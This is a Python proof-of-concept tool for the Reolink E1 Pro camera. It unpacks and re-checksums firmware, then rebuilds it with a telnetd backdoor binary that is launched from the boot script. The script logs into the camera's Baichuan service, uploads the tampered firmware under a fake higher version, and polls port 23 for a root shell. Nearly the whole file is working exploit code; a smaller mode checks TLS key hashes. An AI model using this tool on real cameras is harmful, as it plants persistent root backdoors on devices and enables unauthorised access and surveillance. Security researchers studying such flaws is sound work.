#!/usr/bin/env python3
# /// script
# requires-python = ">=3.10"
# dependencies = ["pycryptodome"]
# ///
"""re0link — Reolink E1 Pro PoCs (one entry point).

  main.py pak list <stock.pak>
  main.py pak extract <stock.pak> <outdir>
  main.py pak build <stock.pak> <app.ubi> <out.pak>
  main.py pak build-pwn <stock.pak> <out.pak>   (rebuild app with the telnetd backdoor)
  main.py tls <firmware.zip|firmware.pak|dir>   (print self.key/self.crt md5)
  main.py probe <camera-ip>                     (read-only Baichuan VersionInfo)
  main.py root <camera-ip> [stock.pak]          (download/build/flash; port 23 root)

The pak CRC scheme (validated against the stock pak):
  field@+4 = crc32_raw(data[0x728:] + u32_le(2) + header[0xC:0x34C])
  crc32_raw = standard reflected CRC-32 with init 0 and no final inversion.

Baichuan framing/crypto ported from starkillerOG/reolink_aio (MIT).
Needs: mksquashfs, unsquashfs, ubinize (mtd-utils), and an ARM cross-compiler
(arm-linux-gnueabihf-gcc, or set CC) to build the ttd payload from ttd.c.
"""
import hashlib
import json
import os
import re
import shutil
import socket
import struct
import subprocess
import sys
import tempfile
import time
import urllib.request
import zipfile
import zlib

from Crypto.Cipher import AES

HERE = os.path.dirname(os.path.abspath(__file__))
# UBI geometry of the E1 Pro app volume: 128 KiB erase block, 4 KiB header per block.
PEB, DATA = 131072, 4096
LEB = PEB - DATA
# Pak layouts. The header CRC covers the file from the first section to the end,
# then u32(2), then the header records up to crc_hdr_end.
#   app:    E1 Pro -- UBI `app` volume (loader, fdt, uboot, kernel, rootfs, app)
#   rootfs: E1     -- plain squashfs `rootfs` (uboot, kernel, rootfs)
LAYOUTS = {
    "app":    {"crc_from": 0x728, "crc_hdr_end": 0x34C},
    "rootfs": {"crc_from": 0x584, "crc_hdr_end": 0x28C},
}
MAGIC = bytes.fromhex("f0debc0a")
XML_KEY = [0x1F, 0x2D, 0x3C, 0x4B, 0x5A, 0x69, 0x78, 0xFF]
AES_IV = b"0123456789abcdef"
CHUNK = 32768
REOLINK_API = "https://reolink.com/wp-json/reo-v2/download"

LOGIN_XML = """<?xml version="1.0" encoding="UTF-8" ?>
<body>
<LoginUser version="1.1">
<userName>{userName}</userName>
<password>{password}</password>
<userVer>1</userVer>
</LoginUser>
<LoginNet version="1.1">
<type>LAN</type>
<udpPort>0</udpPort>
</LoginNet>
</body>
"""

UPGRADE_FILE_INFO = """<?xml version="1.0" encoding="UTF-8" ?>
<body>
<ConfigFileInfo version="1.1">
<fileName>{file_name}</fileName>
<fileSize>{file_size}</fileSize>
<updateParameter>{update_parameter}</updateParameter>
<channelBits>{channel_bits}</channelBits>
</ConfigFileInfo>
</body>"""

BINARY_DATA_EXTENSION_XML = """<?xml version="1.0" encoding="UTF-8" ?>
<Extension version="1.1">
<binaryData>1</binaryData>
</Extension>
"""


# --- pak format --------------------------------------------------------------

def sections(data):
    """Return [(name, version, offset, size)] for the header's 0x40-byte records.

    Records start at 0x0C. The offset/size fields sit at +0x34 in some builds
    and +0x38 in others, so try both and keep the base whose offsets chain
    end-to-end (b.offset == a.offset + a.size).
    """
    if data[:4] != b"\x13\x59\x72\x32":
        return []
    best = None
    for fb in (0x34, 0x38):
        es = []
        off = 0x0C
        while off + 0x40 <= 0x300:
            name = data[off:off + 16].split(b"\0")[0].decode("ascii", "replace")
            ver = data[off + 0x20:off + 0x30].split(b"\0")[0].decode("ascii", "replace")
            if name and ver:
                poff, psize = struct.unpack_from("<II", data, off + fb)
                es.append((name, ver, poff, psize))
            off += 0x40
        score = sum(1 for a, b in zip(es, es[1:]) if b[2] and b[2] == a[2] + a[3])
        if best is None or score > best[0]:
            best = (score, es)
    return best[1]


def rawcrc(d):
    return zlib.crc32(d, 0xffffffff) ^ 0xffffffff


def pak_layout(data):
    """Return (layout, section) for a stock pak: app (E1 Pro) or rootfs (E1)."""
    secs = sections(data)
    for name in ("app", "rootfs"):
        for s in secs:
            if s[0] == name:
                return name, s
    raise SystemExit("no app/rootfs section in the pak")


def build(orig, img, out, layout, sec):
    d = bytearray(open(orig, "rb").read())
    blob = open(img, "rb").read()
    off, size = sec[2], sec[3]
    assert len(blob) <= size, "section image too large"
    d[off:off + size] = blob + b"\xff" * (size - len(blob))
    lo = LAYOUTS[layout]
    c = rawcrc(bytes(d[lo["crc_from"]:]) + struct.pack("<I", 2) +
               bytes(d[0xC:lo["crc_hdr_end"]]))
    struct.pack_into("<I", d, 4, c)
    open(out, "wb").write(d)
    print(f"wrote {out} ({len(d)} bytes, crc {c:08x})")


def ubi_to_squashfs(ubi):
    """Concatenate the LEB payloads of the app volume (PEB 2..) into a squashfs."""
    out = bytearray()
    for peb in range(2, len(ubi) // PEB):
        out += ubi[peb * PEB + DATA:peb * PEB + DATA + LEB]
    assert out[:4] == b"hsqs", "not a squashfs after UBI extraction"
    return bytes(out)


def squashfs_to_ubi(sq, out):
    """Truncate to bytes_used and wrap in a UBI image sized for the app section."""
    with open(sq, "r+b") as f:
        used = struct.unpack_from("<Q", f.read(0x30), 0x28)[0]
        f.truncate(used)
    ini = sq + ".ini"
    open(ini, "w").write(
        f"[app]\nmode=ubi\nimage={os.path.abspath(sq)}\n"
        "vol_id=0\nvol_type=dynamic\nvol_name=app\n")
    subprocess.run(["ubinize", "-o", out, "-m", "2048", "-p", str(PEB), ini], check=True)


def build_ttd():
    """Return the ttd payload, compiling it from ttd.c if not already present."""
    ttd = os.path.join(HERE, "ttd")
    if not os.path.exists(ttd):
        subprocess.run([os.environ.get("CC", "arm-linux-gnueabihf-gcc"),
                        "-nostdlib", "-static", "-Os", "-s", "-fno-ident",
                        "-Wl,--build-id=none", "-o", ttd, os.path.join(HERE, "ttd.c")], check=True)
    return ttd


def bump_version(ver):
    """Next fake version above `ver`: 4417_2412122130 -> 4419_8888888888."""
    try:
        num = int(ver.split("_")[0])
    except (ValueError, IndexError):
        num = 4000
    return f"{num + 2}_8888888888"


def app_dir(tree):
    """The directory holding vg_boot.sh: the squashfs root or /mnt/app."""
    for cand in (tree, os.path.join(tree, "mnt", "app")):
        if os.path.exists(os.path.join(cand, "vg_boot.sh")):
            return cand
    for dp, _, fs in os.walk(tree):
        if "vg_boot.sh" in fs:
            return dp
    raise SystemExit("vg_boot.sh not found in the squashfs")


def squashfs_params(sq):
    """Compression name, level (or None) and block size of a squashfs image."""
    out = subprocess.run(["unsquashfs", "-s", sq], capture_output=True, text=True).stdout
    comp, level, block = "gzip", None, "131072"
    for line in out.splitlines():
        s = line.strip()
        if s.startswith("Compression "):
            comp = s.split()[1]
        elif s.lower().startswith("compression-level"):
            level = s.split()[1]
        elif s.startswith("Block size "):
            block = s.split()[2]
    return comp, level, block


def inject(base, newver):
    """Add the backdoor, start it at boot, bump the version so the updater flashes."""
    shutil.copy(build_ttd(), os.path.join(base, "ttd"))
    os.chmod(os.path.join(base, "ttd"), 0o755)

    boot = os.path.join(base, "vg_boot.sh")
    lines = open(boot).read().splitlines()
    if not any("/mnt/app/ttd" in ln for ln in lines):
        lines.insert(0, "/mnt/app/ttd &")
        open(boot, "w").write("\n".join(lines) + "\n")

    open(os.path.join(base, "version_file"), "w").write(newver)
    vj = os.path.join(base, "version.json")
    if os.path.exists(vj):
        v = json.load(open(vj))
        v["main_ver"] = newver
        for f in v.get("files", []):
            if f.get("id") in ("app", "rootfs"):
                prefix = f.get("ver", "").rsplit(".", 1)[0]
                f["ver"] = (prefix + "." if prefix else "") + newver
        json.dump(v, open(vj, "w"), indent=4)


def build_pwn(stock, out):
    """Rebuild the stock pak's app/rootfs with the telnetd backdoor.

    Returns the fake version string put into the pak.
    """
    wd = tempfile.mkdtemp(prefix="re0link_")
    try:
        data = open(stock, "rb").read()
        layout, sec = pak_layout(data)
        blob = data[sec[2]:sec[2] + sec[3]]
        sq = os.path.join(wd, "orig.squashfs")
        open(sq, "wb").write(ubi_to_squashfs(blob) if blob[:4] in (b"UBI#", b"UBI!") else blob)
        tree = os.path.join(wd, "tree")
        subprocess.run(["unsquashfs", "-q", "-n", "-d", tree, sq], check=True)
        base = app_dir(tree)
        vf = os.path.join(base, "version_file")
        ver = open(vf).read().strip() if os.path.exists(vf) else "4000_0000000000"
        newver = bump_version(ver)
        inject(base, newver)
        comp, level, block = squashfs_params(sq)
        new_sq = os.path.join(wd, "new.squashfs")
        args = ["mksquashfs", tree, new_sq, "-comp", comp]
        if level:
            args += ["-Xcompression-level", level]
        args += ["-b", block, "-all-root", "-noappend", "-quiet"]
        subprocess.run(args, check=True)
        if layout == "app":
            new_ubi = os.path.join(wd, "new.ubi")
            squashfs_to_ubi(new_sq, new_ubi)
            build(stock, new_ubi, out, layout, sec)
        else:
            build(stock, new_sq, out, layout, sec)
        return newver
    finally:
        shutil.rmtree(wd, ignore_errors=True)


# --- TLS key check -----------------------------------------------------------

def md5(path):
    h = hashlib.md5()
    with open(path, "rb") as f:
        for chunk in iter(lambda: f.read(1 << 20), b""):
            h.update(chunk)
    return h.hexdigest()


def keys(root):
    for dp, _, fs in os.walk(root):
        for fn in fs:
            if fn.lower() in ("self.key", "self.crt"):
                p = os.path.join(dp, fn)
                print(f"{md5(p)}  {os.path.relpath(p, root)}")


def check(path, wd):
    if os.path.isdir(path):
        keys(path)
    elif path.lower().endswith(".zip"):
        d = os.path.join(wd, "z")
        os.makedirs(d, exist_ok=True)
        subprocess.run(["unzip", "-o", "-q", path, "-d", d], capture_output=True)
        for dp, _, fs in os.walk(d):
            for fn in fs:
                check(os.path.join(dp, fn), wd)
    else:
        data = open(path, "rb").read()
        for _name, _ver, off, size in sections(data):
            blob = data[off:off + size]
            if blob[:4] in (b"UBI#", b"UBI!"):
                blob = ubi_to_squashfs(blob)
            if blob[:4] != b"hsqs":
                continue
            sq = os.path.join(wd, "sec.sqsh")
            open(sq, "wb").write(blob)
            dest = os.path.join(wd, "x")
            shutil.rmtree(dest, ignore_errors=True)
            if subprocess.run(["unsquashfs", "-q", "-n", "-d", dest, sq],
                              capture_output=True).returncode == 0:
                keys(dest)


# --- Baichuan (port 9000) ----------------------------------------------------

def xor_bc(buf, offset):
    key = bytes(XML_KEY[(offset + i) % 8] ^ offset for i in range(8))
    ks = (key * (len(buf) // 8 + 1))[:len(buf)]
    return bytes(a ^ b for a, b in zip(buf, ks))


def md5_modern(s):
    return hashlib.md5(s.encode()).hexdigest()[:31].upper()


def xml_value(text, tag):
    m = re.search(rf"<{tag}>([^<]*)</{tag}>", text)
    return m.group(1) if m else None


class Baichuan:
    def __init__(self, host, port=9000, timeout=15):
        self.host, self.port, self.timeout = host, port, timeout
        self.sock = None
        self.mess_id = 0
        self.aes_key = None

    def connect(self):
        self.sock = socket.create_connection((self.host, self.port), timeout=self.timeout)
        self.sock.settimeout(self.timeout)

    def close(self):
        if self.sock:
            try:
                self.sock.close()
            except OSError:
                pass
            self.sock = None

    def _recv_exact(self, n):
        buf = bytearray()
        while len(buf) < n:
            d = self.sock.recv(n - len(buf))
            if not d:
                raise ConnectionError("connection closed")
            buf += d
        return bytes(buf)

    def _recv_message(self):
        head = self._recv_exact(20)
        mess_len = int.from_bytes(head[8:12], "little")
        hlen = 24 if head[18:20] in (b"\x14\x64", b"\x00\x00") else 20
        return head + self._recv_exact(hlen - 20 + mess_len), hlen

    def _decrypt(self, data, hlen, enc_type):
        body = data[hlen:]
        if not body:
            return ""
        off, rt = data[12], data[16:18].hex()
        if (hlen == 20 and rt in ("01dd", "12dd")) or enc_type == "bc":
            return xor_bc(body, off).decode("utf8", "replace")
        if (hlen == 20 and rt in ("02dd", "03dd")) or (hlen == 24 and enc_type == "aes"):
            return AES.new(self.aes_key, AES.MODE_CFB, iv=AES_IV, segment_size=128).decrypt(body).decode("utf8", "replace")
        if rt == "00dd":
            return body.decode("utf8", "replace")
        return xor_bc(body, off).decode("utf8", "replace")

    def send(self, cmd_id, body="", extension="", payload=b"", enc_type="aes",
             message_class="1464", mess_id=None, ch_id=250):
        if mess_id is None:
            self.mess_id = (self.mess_id + 1) % 16777216
            mess_id = self.mess_id
        else:
            self.mess_id = mess_id
        mid = bytes([ch_id]) + mess_id.to_bytes(3, "little")
        ext_b, body_b = extension.encode(), body.encode()
        mess_len = len(ext_b) + len(body_b) + len(payload)
        if message_class == "1465":
            header = MAGIC + struct.pack("<I", cmd_id) + struct.pack("<I", mess_len) + mid + bytes.fromhex("12dc1465")
        else:
            header = MAGIC + struct.pack("<I", cmd_id) + struct.pack("<I", mess_len) + mid + bytes.fromhex("00001464") + struct.pack("<I", len(ext_b))
        if mess_len:
            if enc_type == "bc":
                enc = xor_bc(ext_b, ch_id) + xor_bc(body_b, ch_id)
            else:
                c = AES.new(self.aes_key, AES.MODE_CFB, iv=AES_IV, segment_size=128)
                enc = c.encrypt(ext_b) + c.encrypt(body_b)
            enc += payload
        else:
            enc = b""
        self.sock.sendall(header + enc)
        want_mid = int.from_bytes(mid, "little")
        while True:
            data, hlen = self._recv_message()
            if int.from_bytes(data[4:8], "little") != cmd_id or int.from_bytes(data[12:16], "little") != want_mid:
                continue
            if hlen == 24:
                status = int.from_bytes(data[16:18], "little")
                if status not in (0, 200):
                    raise RuntimeError(f"cmd {cmd_id} status {status}: {self._decrypt(data, hlen, enc_type)[:300]}")
            return self._decrypt(data, hlen, enc_type)

    def login(self, username="admin", password=""):
        resp = self.send(1, message_class="1465", enc_type="bc")
        nonce = xml_value(resp, "nonce")
        if not nonce:
            raise RuntimeError(f"no nonce in reply: {resp[:300]}")
        self.aes_key = md5_modern(f"{nonce}-{password}")[0:16].encode()
        body = LOGIN_XML.format(userName=md5_modern(f"{username}{nonce}"),
                                password=md5_modern(f"{password}{nonce}"))
        return self.send(1, body=body, enc_type="bc")

    def upload_firmware(self, firmware, file_name):
        mess_id = (self.mess_id + 1) % 16777216
        xml = UPGRADE_FILE_INFO.format(file_name=file_name, file_size=len(firmware),
                                       update_parameter=0, channel_bits=0)
        self.send(67, body=xml, enc_type="aes", mess_id=mess_id)
        n = (len(firmware) + CHUNK - 1) // CHUNK
        print(f"uploading {len(firmware)} bytes in {n} chunks")
        for i in range(n):
            self.send(67, extension=BINARY_DATA_EXTENSION_XML,
                      payload=firmware[i * CHUNK:(i + 1) * CHUNK],
                      enc_type="aes", mess_id=mess_id)
            if i % 50 == 0 or i == n - 1:
                print(f"  chunk {i + 1}/{n}")


def _open(url):
    return urllib.request.urlopen(urllib.request.Request(url, headers={"User-Agent": "re0link-poc"}), timeout=30)


def _strip(s):
    return re.sub(r"[（(].*?[）)]", "", s).replace(" ", "")


def download_stock_pak(hardware, model, dest_dir):
    """Download the .pak matching this hardware/model from Reolink's download center."""
    def get_json(url):
        with _open(url) as r:
            return json.load(r)

    sel = get_json(f"{REOLINK_API}/hardware-version/selection-list?lang=en&country=US")
    hw, mod = _strip(hardware), _strip(model)
    hit = next(it for it in sel["items"]
               if _strip(it["title"]) == hw and _strip(it["downloadProduct"]["title"]) == mod)
    fw = get_json(f"{REOLINK_API}/firmware/?dlProductId={hit['downloadProduct']['id']}"
                  f"&hardwareVersion={hit['id']}&lang=en")
    url = fw["data"][0]["firmwares"][0]["url"]
    print(f"firmware: {url}")
    zpath = os.path.join(dest_dir, "stock.zip")
    with _open(url) as r, open(zpath, "wb") as f:
        shutil.copyfileobj(r, f)
    with zipfile.ZipFile(zpath) as z:
        pak_name = next(n for n in z.namelist() if n.endswith(".pak"))
        return z.extract(pak_name, dest_dir)


def pwn_name(stock, newver):
    """Bump the stock pak filename's version so the updater flashes it."""
    parts = os.path.basename(stock).split(".")
    parts[1] = newver
    return ".".join(parts)


def wait_root(ip, timeout=240):
    end = time.time() + timeout
    while time.time() < end:
        try:
            s = socket.create_connection((ip, 23), timeout=2)
            s.settimeout(3)
            s.sendall(b"id\n")
            out = s.recv(512)
            s.close()
            if b"uid=0" in out:
                return out.decode("utf-8", "replace")
        except OSError:
            pass
        time.sleep(2)
    return None


# --- CLI ---------------------------------------------------------------------

def cmd_pak(args):
    sub = args[0] if args else None
    if sub == "list":
        for name, ver, off, size in sections(open(args[1], "rb").read(0x600)):
            print(f"{name:8} {ver:12} off=0x{off:08x} size=0x{size:08x}")
    elif sub == "extract":
        data = open(args[1], "rb").read()
        os.makedirs(args[2], exist_ok=True)
        for name, _ver, off, size in sections(data[:0x600]):
            if off and size:
                open(os.path.join(args[2], name), "wb").write(data[off:off + size])
                print(name, hex(off), size)
    elif sub == "build":
        build(args[1], args[2], args[3])
    elif sub == "build-pwn":
        build_pwn(args[1], args[2])
    else:
        print(__doc__)


def cmd_tls(args):
    for path in args:
        wd = tempfile.mkdtemp(prefix="keycheck_")
        try:
            check(path, wd)
        finally:
            shutil.rmtree(wd, ignore_errors=True)


def cmd_root(args):
    ip = args[0]
    stock = args[1] if len(args) > 1 else None
    password = os.environ.get("REOLINK_PASSWORD", "")
    bc = Baichuan(ip)
    bc.connect()
    try:
        bc.login("admin", password)
        info = bc.send(80, enc_type="aes")
        with tempfile.TemporaryDirectory(prefix="re0link_") as wd:
            if stock is None:
                stock = download_stock_pak(xml_value(info, "hardwareVersion"),
                                           xml_value(info, "name"), wd)
            pwn = os.path.join(wd, "pwn.pak")
            newver = build_pwn(stock, pwn)
            name = pwn_name(stock, newver)
            print(f"uploading as {name}")
            bc.upload_firmware(open(pwn, "rb").read(), name)
    finally:
        bc.close()
    print("upload done; camera flashes and reboots on its own")
    print("waiting for root shell on port 23...")
    print(wait_root(ip) or "no root shell yet")


def cmd_probe(args):
    bc = Baichuan(args[0])
    bc.connect()
    try:
        bc.login("admin", os.environ.get("REOLINK_PASSWORD", ""))
        print(bc.send(80, enc_type="aes"))
    finally:
        bc.close()


def main():
    if len(sys.argv) < 2:
        raise SystemExit(__doc__)
    cmd, args = sys.argv[1], sys.argv[2:]
    if cmd == "pak":
        cmd_pak(args)
    elif cmd == "tls":
        cmd_tls(args)
    elif cmd == "probe":
        cmd_probe(args)
    elif cmd == "root":
        cmd_root(args)
    else:
        raise SystemExit(__doc__)


if __name__ == "__main__":
    main()
